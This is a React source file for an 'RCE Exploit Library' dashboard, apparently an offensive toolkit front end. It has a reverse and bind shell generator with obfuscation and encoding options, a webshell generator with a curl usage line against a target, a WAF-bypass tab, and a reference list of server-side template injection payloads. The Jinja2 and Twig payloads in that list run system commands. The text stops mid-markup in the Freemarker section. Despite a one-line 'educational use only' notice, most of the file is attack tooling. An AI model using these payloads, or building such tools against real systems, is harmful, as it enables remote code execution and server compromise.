'use client';

import React, { useState, useEffect, useCallback } from 'react';
import { 
  Shield, Terminal, Bug, Code2, Search, Copy, Check, AlertTriangle,
  ChevronDown, ChevronRight, Eye, EyeOff, Download, RefreshCw,
  Lock, Unlock, FileCode, Cpu, Network, Zap, Target, Filter,
  BookOpen, Key, Skull, Crosshair, Activity, Database, Globe,
  FileText, Command, Braces, Webhook, Fingerprint, Radio,
  Server, Cloud, Layers, Package, AlertCircle, Info, X
} from 'lucide-react';
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '@/components/ui/card';
import { Tabs, TabsContent, TabsList, TabsTrigger } from '@/components/ui/tabs';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Label } from '@/components/ui/label';
import { Badge } from '@/components/ui/badge';
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from '@/components/ui/select';
import { Textarea } from '@/components/ui/textarea';
import { Separator } from '@/components/ui/separator';
import { ScrollArea } from '@/components/ui/scroll-area';

// Types
interface CVEEntry {
  cveId: string;
  title: string;
  severity: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
  cvss: number;
  category: string;
  affectedSoftware: string[];
  affectedVersions: string;
  description: string;
  exploitationSteps: string[];
  detectionSignatures: string[];
  patchInfo: string;
  references: string[];
  payloadExamples: string[];
  mitigation: string;
}

interface ReverseShellConfig {
  type: string;
  ip: string;
  port: number;
  encoding: string;
  os: string;
  obfuscation: boolean;
}

interface WebshellConfig {
  language: string;
  type: string;
  password: string;
  obfuscation: boolean;
}

const PORT = 3134;

// Severity color mapping
const getSeverityColor = (severity: string) => {
  switch (severity) {
    case 'CRITICAL': return 'bg-red-500 text-white';
    case 'HIGH': return 'bg-orange-500 text-white';
    case 'MEDIUM': return 'bg-yellow-500 text-black';
    case 'LOW': return 'bg-green-500 text-white';
    default: return 'bg-gray-500 text-white';
  }
};

const getSeverityIcon = (severity: string) => {
  switch (severity) {
    case 'CRITICAL': return <Skull className="w-4 h-4" />;
    case 'HIGH': return <AlertTriangle className="w-4 h-4" />;
    case 'MEDIUM': return <AlertCircle className="w-4 h-4" />;
    case 'LOW': return <Info className="w-4 h-4" />;
    default: return <Info className="w-4 h-4" />;
  }
};

export default function RCELibraryDashboard() {
  const [activeTab, setActiveTab] = useState('exploits');
  
  // Exploit DB state
  const [exploits, setExploits] = useState<CVEEntry[]>([]);
  const [selectedExploit, setSelectedExploit] = useState<CVEEntry | null>(null);
  const [searchTerm, setSearchTerm] = useState('');
  const [filterCategory, setFilterCategory] = useState('all');
  const [filterSeverity, setFilterSeverity] = useState('all');
  const [loadingExploits, setLoadingExploits] = useState(false);
  
  // Payload generator state
  const [reverseShellConfig, setReverseShellConfig] = useState<ReverseShellConfig>({
    type: 'bash',
    ip: '10.10.14.15',
    port: 4444,
    encoding: 'none',
    os: 'linux',
    obfuscation: false
  });
  const [generatedPayload, setGeneratedPayload] = useState('');
  const [copied, setCopied] = useState(false);
  
  // Bind shell state
  const [bindShellType, setBindShellType] = useState('netcat');
  const [bindPort, setBindPort] = useState(4444);
  const [bindPayload, setBindPayload] = useState('');
  
  // Webshell state
  const [webshellConfig, setWebshellConfig] = useState<WebshellConfig>({
    language: 'php',
    type: 'simple',
    password: 'cmd',
    obfuscation: false
  });
  const [webshellPayload, setWebshellPayload] = useState('');
  
  // Detection state
  const [detectionInput, setDetectionInput] = useState('');
  const [detectionResults, setDetectionResults] = useState<any>(null);
  
  // WAF Bypass state
  const [wafType, setWafType] = useState('cloudflare');
  const [payloadType, setPayloadType] = useState('rce');
  const [originalPayload, setOriginalPayload] = useState('');
  const [bypassResults, setBypassResults] = useState<any>(null);
  
  // Categories state
  const [categories, setCategories] = useState<any[]>([]);

  // Fetch exploits on mount
  useEffect(() => {
    fetchExploits();
    fetchCategories();
  }, []);

  const fetchExploits = useCallback(async () => {
    setLoadingExploits(true);
    try {
      const res = await fetch(`/api/exploits/list?XTransformPort=${PORT}`);
      const data = await res.json();
      setExploits(data.exploits || []);
    } catch (error) {
      console.error('Failed to fetch exploits:', error);
    } finally {
      setLoadingExploits(false);
    }
  }, []);

  const fetchCategories = useCallback(async () => {
    try {
      const res = await fetch(`/api/categories/list?XTransformPort=${PORT}`);
      const data = await res.json();
      setCategories(data.categories || []);
    } catch (error) {
      console.error('Failed to fetch categories:', error);
    }
  }, []);

  const copyToClipboard = async (text: string) => {
    try {
      await navigator.clipboard.writeText(text);
      setCopied(true);
      setTimeout(() => setCopied(false), 2000);
    } catch (err) {
      console.error('Copy failed:', err);
    }
  };

  const generateReverseShell = async () => {
    try {
      const res = await fetch(`/api/generate/reverse-shell?XTransformPort=${PORT}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(reverseShellConfig)
      });
      const data = await res.json();
      setGeneratedPayload(data.payload || 'Error generating payload');
    } catch (error) {
      console.error('Error generating payload:', error);
      setGeneratedPayload('Error generating payload');
    }
  };

  const generateBindShell = async () => {
    try {
      const res = await fetch(`/api/generate/bind-shell?XTransformPort=${PORT}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ type: bindShellType, port: bindPort })
      });
      const data = await res.json();
      setBindPayload(data.payload || 'Error generating payload');
    } catch (error) {
      console.error('Error generating bind shell:', error);
      setBindPayload('Error generating payload');
    }
  };

  const generateWebshell = async () => {
    try {
      const res = await fetch(`/api/payload/webshell?XTransformPort=${PORT}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(webshellConfig)
      });
      const data = await res.json();
      setWebshellPayload(data.payload || 'Error generating webshell');
    } catch (error) {
      console.error('Error generating webshell:', error);
      setWebshellPayload('Error generating webshell');
    }
  };

  const testDetection = async () => {
    if (!detectionInput.trim()) return;
    try {
      const res = await fetch(`/api/detect/signature?XTransformPort=${PORT}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ input: detectionInput })
      });
      const data = await res.json();
      setDetectionResults(data);
    } catch (error) {
      console.error('Error testing detection:', error);
    }
  };

  const getWafBypasses = async () => {
    if (!originalPayload.trim()) return;
    try {
      const res = await fetch(`/api/waf/bypass?XTransformPort=${PORT}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ wafType, payloadType, originalPayload })
      });
      const data = await res.json();
      setBypassResults(data);
    } catch (error) {
      console.error('Error getting WAF bypasses:', error);
    }
  };

  // Filtered exploits
  const filteredExploits = exploits.filter(exploit => {
    const matchesSearch = searchTerm === '' || 
      exploit.cveId.toLowerCase().includes(searchTerm.toLowerCase()) ||
      exploit.title.toLowerCase().includes(searchTerm.toLowerCase()) ||
      exploit.description.toLowerCase().includes(searchTerm.toLowerCase());
    
    const matchesCategory = filterCategory === 'all' ||
      exploit.category.toLowerCase().includes(filterCategory.toLowerCase());
    
    const matchesSeverity = filterSeverity === 'all' ||
      exploit.severity === filterSeverity.toUpperCase();
    
    return matchesSearch && matchesCategory && matchesSeverity;
  });

  return (
    <div className="w-full space-y-6 p-6">
      {/* Header */}
      <div className="flex items-center justify-between">
        <div className="flex items-center gap-3">
          <div className="p-3 bg-gradient-to-br from-red-600 to-orange-600 rounded-xl shadow-lg">
            <Shield className="w-8 h-8 text-white" />
          </div>
          <div>
            <h1 className="text-3xl font-bold bg-gradient-to-r from-red-600 to-orange-600 bg-clip-text text-transparent">
              RCE Exploit Library
            </h1>
            <p className="text-muted-foreground">Remote Code Execution Database & Payload Generator</p>
          </div>
        </div>
        <Badge variant="outline" className="text-sm px-3 py-1">
          <Radio className="w-3 h-3 mr-1 animate-pulse text-green-500" />
          Port {PORT}
        </Badge>
      </div>

      {/* Stats Cards */}
      <div className="grid grid-cols-2 md:grid-cols-4 gap-4">
        <Card className="border-l-4 border-l-red-500">
          <CardContent className="pt-4 pb-4">
            <div className="flex items-center justify-between">
              <div>
                <p className="text-sm text-muted-foreground">Total CVEs</p>
                <p className="text-2xl font-bold">{exploits.length}</p>
              </div>
              <Database className="w-8 h-8 text-red-500 opacity-50" />
            </div>
          </CardContent>
        </Card>
        <Card className="border-l-4 border-l-orange-500">
          <CardContent className="pt-4 pb-4">
            <div className="flex items-center justify-between">
              <div>
                <p className="text-sm text-muted-foreground">Critical</p>
                <p className="text-2xl font-bold text-red-500">
                  {exploits.filter(e => e.severity === 'CRITICAL').length}
                </p>
              </div>
              <Skull className="w-8 h-8 text-orange-500 opacity-50" />
            </div>
          </CardContent>
        </Card>
        <Card className="border-l-4 border-l-yellow-500">
          <CardContent className="pt-4 pb-4">
            <div className="flex items-center justify-between">
              <div>
                <p className="text-sm text-muted-foreground">Categories</p>
                <p className="text-2xl font-bold">{categories.length}</p>
              </div>
              <Layers className="w-8 h-8 text-yellow-500 opacity-50" />
            </div>
          </CardContent>
        </Card>
        <Card className="border-l-4 border-l-blue-500">
          <CardContent className="pt-4 pb-4">
            <div className="flex items-center justify-between">
              <div>
                <p className="text-sm text-muted-foreground">Payload Types</p>
                <p className="text-2xl font-bold">15+</p>
              </div>
              <Terminal className="w-8 h-8 text-blue-500 opacity-50" />
            </div>
          </CardContent>
        </Card>
      </div>

      {/* Main Tabs */}
      <Tabs value={activeTab} onValueChange={setActiveTab} className="space-y-4">
        <TabsList className="grid w-full grid-cols-3 md:grid-cols-6 lg:w-auto lg:inline-grid">
          <TabsTrigger value="exploits" className="gap-2">
            <Bug className="w-4 h-4" />
            <span className="hidden sm:inline">Exploit DB</span>
          </TabsTrigger>
          <TabsTrigger value="payloads" className="gap-2">
            <Terminal className="w-4 h-4" />
            <span className="hidden sm:inline">Payloads</span>
          </TabsTrigger>
          <TabsTrigger value="webshells" className="gap-2">
            <FileCode className="w-4 h-4" />
            <span className="hidden sm:inline">Web Shells</span>
          </TabsTrigger>
          <TabsTrigger value="ssti" className="gap-2">
            <Braces className="w-4 h-4" />
            <span className="hidden sm:inline">SSTI</span>
          </TabsTrigger>
          <TabsTrigger value="detection" className="gap-2">
            <Fingerprint className="w-4 h-4" />
            <span className="hidden sm:inline">Detection</span>
          </TabsTrigger>
          <TabsTrigger value="wafbypass" className="gap-2">
            <Unlock className="w-4 h-4" />
            <span className="hidden sm:inline">WAF Bypass</span>
          </TabsTrigger>
        </TabsList>

        {/* ==================== EXPLOIT DATABASE TAB ==================== */}
        <TabsContent value="exploits" className="space-y-4">
          <Card>
            <CardHeader>
              <CardTitle className="flex items-center gap-2">
                <Database className="w-5 h-5" />
                RCE Exploit Database
              </CardTitle>
              <CardDescription>
                Comprehensive database of Remote Code Execution vulnerabilities with exploitation details
              </CardDescription>
            </CardHeader>
            <CardContent>
              {/* Filters */}
              <div className="flex flex-col md:flex-row gap-4 mb-6">
                <div className="relative flex-1">
                  <Search className="absolute left-3 top-1/2 transform -translate-y-1/2 w-4 h-4 text-muted-foreground" />
                  <Input
                    placeholder="Search CVEs, titles, descriptions..."
                    value={searchTerm}
                    onChange={(e) => setSearchTerm(e.target.value)}
                    className="pl-10"
                  />
                </div>
                <Select value={filterCategory} onValueChange={setFilterCategory}>
                  <SelectTrigger className="w-full md:w-[200px]">
                    <SelectValue placeholder="All Categories" />
                  </SelectTrigger>
                  <SelectContent>
                    <SelectItem value="all">All Categories</SelectItem>
                    <SelectItem value="web-app-rce">Web Application RCE</SelectItem>
                    <SelectItem value="deserialization">Deserialization RCE</SelectItem>
                    <SelectItem value="ssti">Template Engine RCE</SelectItem>
                    <SelectItem value="file-upload">File Upload RCE</SelectItem>
                    <SelectItem value="cmd-injection">Command Injection</SelectItem>
                    <SelectItem value="ssrf-to-rce">SSRF-to-RCE Chains</SelectItem>
                  </SelectContent>
                </Select>
                <Select value={filterSeverity} onValueChange={setFilterSeverity}>
                  <SelectTrigger className="w-full md:w-[150px]">
                    <SelectValue placeholder="All Severities" />
                  </SelectTrigger>
                  <SelectContent>
                    <SelectItem value="all">All Severities</SelectItem>
                    <SelectItem value="CRITICAL">Critical</SelectItem>
                    <SelectItem value="HIGH">High</SelectItem>
                    <SelectItem value="MEDIUM">Medium</SelectItem>
                    <SelectItem value="LOW">Low</SelectItem>
                  </SelectContent>
                </Select>
                <Button onClick={fetchExploits} variant="outline" size="icon">
                  <RefreshCw className={`w-4 h-4 ${loadingExploits ? 'animate-spin' : ''}`} />
                </Button>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-3 gap-4">
                {/* Exploit List */}
                <div className="lg:col-span-1">
                  <ScrollArea className="h-[600px] rounded-md border">
                    <div className="p-2 space-y-2">
                      {filteredExploits.map((exploit) => (
                        <Card
                          key={exploit.cveId}
                          className={`cursor-pointer transition-all hover:shadow-md ${
                            selectedExploit?.cveId === exploit.cveId ? 'ring-2 ring-primary' : ''
                          }`}
                          onClick={() => setSelectedExploit(exploit)}
                        >
                          <CardContent className="p-3">
                            <div className="flex items-start justify-between gap-2">
                              <div className="min-w-0 flex-1">
                                <Badge className={`${getSeverityColor(exploit.severity)} text-xs mb-1`}>
                                  {getSeverityIcon(exploit.severity)}
                                  <span className="ml-1">{exploit.severity}</span>
                                </Badge>
                                <p className="font-mono text-sm font-semibold truncate">{exploit.cveId}</p>
                                <p className="text-xs text-muted-foreground line-clamp-2 mt-1">{exploit.title}</p>
                              </div>
                              <Badge variant="outline" className="text-xs shrink-0">
                                CVSS {exploit.cvss}
                              </Badge>
                            </div>
                          </CardContent>
                        </Card>
                      ))}
                      {filteredExploits.length === 0 && (
                        <div className="p-8 text-center text-muted-foreground">
                          <Search className="w-12 h-12 mx-auto mb-2 opacity-50" />
                          <p>No exploits found matching your criteria</p>
                        </div>
                      )}
                    </div>
                  </ScrollArea>
                </div>

                {/* Exploit Details */}
                <div className="lg:col-span-2">
                  {selectedExploit ? (
                    <ScrollArea className="h-[600px] rounded-md border">
                      <div className="p-4 space-y-4">
                        {/* Header */}
                        <div className="flex items-start justify-between">
                          <div>
                            <div className="flex items-center gap-2 mb-2">
                              <Badge className={`${getSeverityColor(selectedExploit.severity)}`}>
                                {getSeverityIcon(selectedExploit.severity)}
                                <span className="ml-1">{selectedExploit.severity}</span>
                              </Badge>
                              <Badge variant="outline">CVSS {selectedExploit.cvss}</Badge>
                            </div>
                            <h2 className="text-xl font-bold">{selectedExploit.title}</h2>
                            <p className="font-mono text-sm text-muted-foreground">{selectedExploit.cveId}</p>
                          </div>
                        </div>

                        <Separator />

                        {/* Description */}
                        <div>
                          <h3 className="font-semibold mb-2 flex items-center gap-2">
                            <Info className="w-4 h-4" /> Description
                          </h3>
                          <p className="text-sm text-muted-foreground leading-relaxed">
                            {selectedExploit.description}
                          </p>
                        </div>

                        {/* Category & Software */}
                        <div className="grid grid-cols-2 gap-4">
                          <div>
                            <h4 className="font-medium text-sm mb-1">Category</h4>
                            <Badge variant="secondary">{selectedExploit.category}</Badge>
                          </div>
                          <div>
                            <h4 className="font-medium text-sm mb-1">Affected Versions</h4>
                            <p className="text-xs text-muted-foreground">{selectedExploit.affectedVersions}</p>
                          </div>
                        </div>

                        {/* Affected Software */}
                        <div>
                          <h4 className="font-medium text-sm mb-2">Affected Software</h4>
                          <div className="flex flex-wrap gap-1">
                            {selectedExploit.affectedSoftware.map((sw, i) => (
                              <Badge key={i} variant="outline" className="text-xs">{sw}</Badge>
                            ))}
                          </div>
                        </div>

                        {/* Exploitation Steps */}
                        <div>
                          <h3 className="font-semibold mb-2 flex items-center gap-2">
                            <Target className="w-4 h-4" /> Exploitation Steps
                          </h3>
                          <ol className="list-decimal list-inside space-y-1 text-sm">
                            {selectedExploit.exploitationSteps.map((step, i) => (
                              <li key={i} className="text-muted-foreground pl-2">{step}</li>
                            ))}
                          </ol>
                        </div>

                        {/* Payload Examples */}
                        <div>
                          <h3 className="font-semibold mb-2 flex items-center gap-2">
                            <Code2 className="w-4 h-4" /> Payload Examples
                          </h3>
                          <div className="space-y-2">
                            {selectedExploit.payloadExamples.map((payload, i) => (
                              <div key={i} className="relative">
                                <pre className="bg-slate-900 text-green-400 p-3 rounded-lg text-xs overflow-x-auto">
                                  <code>{payload.length > 200 ? payload.substring(0, 200) + '...' : payload}</code>
                                </pre>
                                <Button
                                  size="sm"
                                  variant="ghost"
                                  className="absolute top-2 right-2"
                                  onClick={() => copyToClipboard(payload)}
                                >
                                  <Copy className="w-3 h-3" />
                                </Button>
                              </div>
                            ))}
                          </div>
                        </div>

                        {/* Detection Signatures */}
                        <div>
                          <h3 className="font-semibold mb-2 flex items-center gap-2">
                            <Fingerprint className="w-4 h-4" /> Detection Signatures
                          </h3>
                          <div className="flex flex-wrap gap-1">
                            {selectedExploit.detectionSignatures.map((sig, i) => (
                              <code key={i} className="bg-red-100 dark:bg-red-950 text-red-800 dark:text-red-300 px-2 py-1 rounded text-xs">
                                {sig}
                              </code>
                            ))}
                          </div>
                        </div>

                        {/* Patch & Mitigation */}
                        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                          <div>
                            <h3 className="font-semibold mb-2 flex items-center gap-2">
                              <Lock className="w-4 h-4" /> Patch Information
                            </h3>
                            <p className="text-sm text-muted-foreground">{selectedExploit.patchInfo}</p>
                          </div>
                          <div>
                            <h3 className="font-semibold mb-2 flex items-center gap-2">
                              <Shield className="w-4 h-4" /> Mitigation
                            </h3>
                            <p className="text-sm text-muted-foreground">{selectedExploit.mitigation}</p>
                          </div>
                        </div>

                        {/* References */}
                        <div>
                          <h3 className="font-semibold mb-2 flex items-center gap-2">
                            <BookOpen className="w-4 h-4" /> References
                          </h3>
                          <ul className="list-disc list-inside space-y-1">
                            {selectedExploit.references.map((ref, i) => (
                              <li key={i}>
                                <a href={ref} target="_blank" rel="noopener noreferrer" className="text-blue-500 hover:underline text-sm break-all">
                                  {ref}
                                </a>
                              </li>
                            ))}
                          </ul>
                        </div>
                      </div>
                    </ScrollArea>
                  ) : (
                    <Card className="h-[600px] flex items-center justify-center">
                      <CardContent className="text-center text-muted-foreground">
                        <Bug className="w-16 h-16 mx-auto mb-4 opacity-50" />
                        <p>Select an exploit to view details</p>
                      </CardContent>
                    </Card>
                  )}
                </div>
              </div>
            </CardContent>
          </Card>
        </TabsContent>

        {/* ==================== PAYLOAD GENERATOR TAB ==================== */}
        <TabsContent value="payloads" className="space-y-4">
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
            {/* Reverse Shell Generator */}
            <Card>
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Terminal className="w-5 h-5" />
                  Reverse Shell Generator
                </CardTitle>
                <CardDescription>Generate reverse shell payloads for various platforms</CardDescription>
              </CardHeader>
              <CardContent className="space-y-4">
                <div className="grid grid-cols-2 gap-4">
                  <div className="space-y-2">
                    <Label>Payload Type</Label>
                    <Select value={reverseShellConfig.type} onValueChange={(v) => setReverseShellConfig({...reverseShellConfig, type: v})}>
                      <SelectTrigger><SelectValue /></SelectTrigger>
                      <SelectContent>
                        <SelectItem value="bash">Bash</SelectItem>
                        <SelectItem value="python">Python</SelectItem>
                        <SelectItem value="php">PHP</SelectItem>
                        <SelectItem value="perl">Perl</SelectItem>
                        <SelectItem value="ruby">Ruby</SelectItem>
                        <SelectItem value="netcat">Netcat</SelectItem>
                        <SelectItem value="ncat">Ncat</SelectItem>
                        <SelectItem value="powershell">PowerShell</SelectItem>
                        <SelectItem value="java">Java</SelectItem>
                        <SelectItem value="nodejs">Node.js</SelectItem>
                        <SelectItem value="awk">AWK</SelectItem>
                        <SelectItem value="socat">Socat</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className="space-y-2">
                    <Label>Target OS</Label>
                    <Select value={reverseShellConfig.os} onValueChange={(v) => setReverseShellConfig({...reverseShellConfig, os: v})}>
                      <SelectTrigger><SelectValue /></SelectTrigger>
                      <SelectContent>
                        <SelectItem value="linux">Linux</SelectItem>
                        <SelectItem value="windows">Windows</SelectItem>
                        <SelectItem value="macos">macOS</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-4">
                  <div className="space-y-2">
                    <Label htmlFor="lhost">LHOST (Your IP)</Label>
                    <Input id="lhost" value={reverseShellConfig.ip} onChange={(e) => setReverseShellConfig({...reverseShellConfig, ip: e.target.value})} />
                  </div>
                  <div className="space-y-2">
                    <Label htmlFor="lport">LPORT (Listen Port)</Label>
                    <Input id="lport" type="number" value={reverseShellConfig.port} onChange={(e) => setReverseShellConfig({...reverseShellConfig, port: parseInt(e.target.value)})} />
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-4">
                  <div className="space-y-2">
                    <Label>Encoding</Label>
                    <Select value={reverseShellConfig.encoding} onValueChange={(v) => setReverseShellConfig({...reverseShellConfig, encoding: v})}>
                      <SelectTrigger><SelectValue /></SelectTrigger>
                      <SelectContent>
                        <SelectItem value="none">None</SelectItem>
                        <SelectItem value="base64">Base64</SelectItem>
                        <SelectItem value="url">URL Encode</SelectItem>
                        <SelectItem value="hex">Hex</SelectItem>
                        <SelectItem value="double-url">Double URL</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className="space-y-2 flex items-end">
                    <label className="flex items-center gap-2 cursor-pointer">
                      <input
                        type="checkbox"
                        checked={reverseShellConfig.obfuscation}
                        onChange={(e) => setReverseShellConfig({...reverseShellConfig, obfuscation: e.target.checked})}
                        className="rounded"
                      />
                      <span className="text-sm">Obfuscate</span>
                    </label>
                  </div>
                </div>

                <Button onClick={generateReverseShell} className="w-full">
                  <Zap className="w-4 h-4 mr-2" /> Generate Reverse Shell
                </Button>

                {generatedPayload && (
                  <div className="relative">
                    <Label className="mb-2 block">Generated Payload</Label>
                    <Textarea
                      value={generatedPayload}
                      readOnly
                      className="font-mono text-xs min-h-[150px] bg-slate-900 text-green-400"
                    />
                    <Button
                      size="sm"
                      variant="secondary"
                      className="absolute top-7 right-2"
                      onClick={() => copyToClipboard(generatedPayload)}
                    >
                      {copied ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                    </Button>
                  </div>
                )}
              </CardContent>
            </Card>

            {/* Bind Shell Generator */}
            <Card>
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Server className="w-5 h-5" />
                  Bind Shell Generator
                </CardTitle>
                <CardDescription>Generate bind shell payloads for the target</CardDescription>
              </CardHeader>
              <CardContent className="space-y-4">
                <div className="grid grid-cols-2 gap-4">
                  <div className="space-y-2">
                    <Label>Payload Type</Label>
                    <Select value={bindShellType} onValueChange={setBindShellType}>
                      <SelectTrigger><SelectValue /></SelectTrigger>
                      <SelectContent>
                        <SelectItem value="netcat">Netcat</SelectItem>
                        <SelectItem value="ncat">Ncat</SelectItem>
                        <SelectItem value="python">Python</SelectItem>
                        <SelectItem value="php">PHP</SelectItem>
                        <SelectItem value="perl">Perl</SelectItem>
                        <SelectItem value="ruby">Ruby</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className="space-y-2">
                    <Label htmlFor="bindport">Listen Port</Label>
                    <Input id="bindport" type="number" value={bindPort} onChange={(e) => setBindPort(parseInt(e.target.value))} />
                  </div>
                </div>

                <Button onClick={generateBindShell} className="w-full">
                  <Zap className="w-4 h-4 mr-2" /> Generate Bind Shell
                </Button>

                {bindPayload && (
                  <div className="relative">
                    <Label className="mb-2 block">Generated Bind Shell</Label>
                    <Textarea
                      value={bindPayload}
                      readOnly
                      className="font-mono text-xs min-h-[150px] bg-slate-900 text-cyan-400"
                    />
                    <Button
                      size="sm"
                      variant="secondary"
                      className="absolute top-7 right-2"
                      onClick={() => copyToClipboard(bindPayload)}
                    >
                      {copied ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                    </Button>
                  </div>
                )}

                <div className="mt-4 p-3 bg-blue-50 dark:bg-blue-950 rounded-lg">
                  <p className="text-sm text-blue-800 dark:text-blue-200">
                    <strong>Note:</strong> After executing the bind shell on the target, connect with:
                    <br /><code className="mt-1 inline-block bg-white dark:bg-gray-900 px-2 py-1 rounded">
                      nc TARGET_IP {bindPort}
                    </code>
                  </p>
                </div>
              </CardContent>
            </Card>
          </div>
        </TabsContent>

        {/* ==================== WEBSHELL TAB ==================== */}
        <TabsContent value="webshells" className="space-y-4">
          <Card>
            <CardHeader>
              <CardTitle className="flex items-center gap-2">
                <FileCode className="w-5 h-5" />
                Webshell Generator
              </CardTitle>
              <CardDescription>Generate webshell payloads for various server technologies</CardDescription>
            </CardHeader>
            <CardContent>
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                <div className="lg:col-span-1 space-y-4">
                  <div className="space-y-2">
                    <Label>Language</Label>
                    <Select value={webshellConfig.language} onValueChange={(v) => setWebshellConfig({...webshellConfig, language: v})}>
                      <SelectTrigger><SelectValue /></SelectTrigger>
                      <SelectContent>
                        <SelectItem value="php">PHP</SelectItem>
                        <SelectItem value="asp">ASP</SelectItem>
                        <SelectItem value="aspx">ASP.NET</SelectItem>
                        <SelectItem value="jsp">JSP</SelectItem>
                        <SelectItem value="python">Python (CGI)</SelectItem>
                        <SelectItem value="perl">Perl (CGI)</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>

                  <div className="space-y-2">
                    <Label>Type</Label>
                    <Select value={webshellConfig.type} onValueChange={(v) => setWebshellConfig({...webshellConfig, type: v})}>
                      <SelectTrigger><SelectValue /></SelectTrigger>
                      <SelectContent>
                        <SelectItem value="simple">Simple One-Liner</SelectItem>
                        <SelectItem value="advanced">Advanced (with output)</SelectItem>
                        <SelectItem value="polyglot">Polyglot (multi-lang)</SelectItem>
                        <SelectItem value="memory">Memory-based</SelectItem>
                        <SelectItem value="image">Image-based</SelectItem>
                        <SelectItem value="pdf">PDF-based</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="password">Password Parameter</Label>
                    <Input id="password" value={webshellConfig.password} onChange={(e) => setWebshellConfig({...webshellConfig, password: e.target.value})} />
                  </div>

                  <label className="flex items-center gap-2 cursor-pointer">
                    <input
                      type="checkbox"
                      checked={webshellConfig.obfuscation}
                      onChange={(e) => setWebshellConfig({...webshellConfig, obfuscation: e.target.checked})}
                      className="rounded"
                    />
                    <span className="text-sm">Basic Obfuscation</span>
                  </label>

                  <Button onClick={generateWebshell} className="w-full">
                    <Zap className="w-4 h-4 mr-2" /> Generate Webshell
                  </Button>

                  <div className="p-3 bg-yellow-50 dark:bg-yellow-950 rounded-lg">
                    <p className="text-sm text-yellow-800 dark:text-yellow-200">
                      <strong>⚠️ Educational Use Only</strong>
                      <br />These tools are for authorized security testing only.
                    </p>
                  </div>
                </div>

                <div className="lg:col-span-2">
                  {webshellPayload ? (
                    <div className="relative">
                      <Label className="mb-2 block">Generated Webshell</Label>
                      <Textarea
                        value={webshellPayload}
                        readOnly
                        className="font-mono text-xs min-h-[400px] bg-slate-900 text-purple-400"
                      />
                      <Button
                        size="sm"
                        variant="secondary"
                        className="absolute top-7 right-2"
                        onClick={() => copyToClipboard(webshellPayload)}
                      >
                        {copied ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                      </Button>
                      
                      <div className="mt-4 p-3 bg-green-50 dark:bg-green-950 rounded-lg">
                        <p className="text-sm text-green-800 dark:text-green-200">
                          <strong>Usage:</strong> POST to this file with parameter <code>{webshellConfig.password}</code>=<code>&lt;command&gt;</code>
                          <br />Example: <code>curl -d "{webshellConfig.password}=id" http://target/shell.php</code>
                        </p>
                      </div>
                    </div>
                  ) : (
                    <Card className="h-[450px] flex items-center justify-center">
                      <CardContent className="text-center text-muted-foreground">
                        <FileCode className="w-16 h-16 mx-auto mb-4 opacity-50" />
                        <p>Configure options and generate a webshell</p>
                      </CardContent>
                    </Card>
                  )}
                </div>
              </div>
            </CardContent>
          </Card>
        </TabsContent>

        {/* ==================== SSTI TAB ==================== */}
        <TabsContent value="ssti" className="space-y-4">
          <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
            <Card>
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Braces className="w-5 h-5" />
                  SSTI Payload Reference
                </CardTitle>
                <CardDescription>Server-Side Template Injection payloads by engine</CardDescription>
              </CardHeader>
              <CardContent>
                <ScrollArea className="h-[500px]">
                  <div className="space-y-4">
                    {/* Jinja2 / Python */}
                    <div className="border rounded-lg p-4">
                      <h4 className="font-semibold mb-2 flex items-center gap-2">
                        <Badge variant="outline">Jinja2/Flask</Badge>
                      </h4>
                      <div className="space-y-2">
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">Basic Test</p>
                          <code className="block bg-slate-900 text-green-400 p-2 rounded text-xs">{{7*7}}</code>
                        </div>
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">MRO Access</p>
                          <code className="block bg-slate-900 text-green-400 p-2 rounded text-xs break-all">{{''.__class__.__mro__}}</code>
                        </div>
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">RCE via subprocess</p>
                          <code className="block bg-slate-900 text-green-400 p-2 rounded text-xs break-all">{{config.__class__.__init__.__globals__['os'].popen('id').read()}}</code>
                        </div>
                      </div>
                    </div>

                    {/* Twig / PHP */}
                    <div className="border rounded-lg p-4">
                      <h4 className="font-semibold mb-2 flex items-center gap-2">
                        <Badge variant="outline">Twig/Symfony</Badge>
                      </h4>
                      <div className="space-y-2">
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">Basic Test</p>
                          <code className="block bg-slate-900 text-cyan-400 p-2 rounded text-xs">{{7*'7'}} → 7777777</code>
                        </div>
                        <div>
                          <p className="text-xs text-muted-foreground mb-1">RCE via filter</p>
                          <code className="block bg-slate-900 text-cyan-400 p-2 rounded text-xs break-all">{{['id']|filter('system')}}</code>
                        </div>
                      </div>
                    </div>

                    {/* Freemarker */}
                    <div className="border rounded-lg p-4">
                      <h4 className="font-semibold mb-2 flex items-center gap-2">
